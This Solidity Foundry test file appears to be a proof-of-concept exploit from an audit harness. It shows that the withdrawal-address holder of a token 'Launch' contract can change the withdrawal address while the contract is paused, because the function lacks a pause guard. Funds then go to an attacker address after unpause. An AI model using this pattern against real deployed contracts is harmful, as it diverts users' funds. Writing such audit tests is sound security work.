// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L02_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupFinalizedGroup();
        _participate();

        // Complete the group so withdraw is allowed
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        // Pause the contract
        vm.prank(admin.addr);
        launch.pause();

        address attackerAddr = address(0xBEEF);
        _attacker(testWithdrawalAddress);
        _attacker(attackerAddr);
        _victim(user1);
        _protocol(address(launch));

        // Redirect withdrawal address while paused (no whenNotPaused guard)
        vm.prank(testWithdrawalAddress);
        bool ok = _bypass(
            "setWithdrawalAddress while paused",
            address(launch),
            abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, attackerAddr)
        );
        assertTrue(ok, "bypass failed");

        // Unpause and withdraw to attacker-controlled address
        vm.prank(admin.addr);
        launch.unpause();

        uint256 amount = launch.getWithdrawableAmountByCurrency(address(currency));
        vm.prank(testWithdrawalAddress);
        launch.withdraw(address(currency), amount);

        assertGt(currency.balanceOf(attackerAddr), 0, "attacker got funds");
    }

    function _setupFinalizedGroup() internal {
        CurrencyConfig memory currencyConfig =
            CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), currencyConfig, settings);
        vm.stopPrank();
    }

    function _participate() internal {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory signature = _signRequest(abi.encode(request));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(request, signature);
        vm.stopPrank();
    }
}
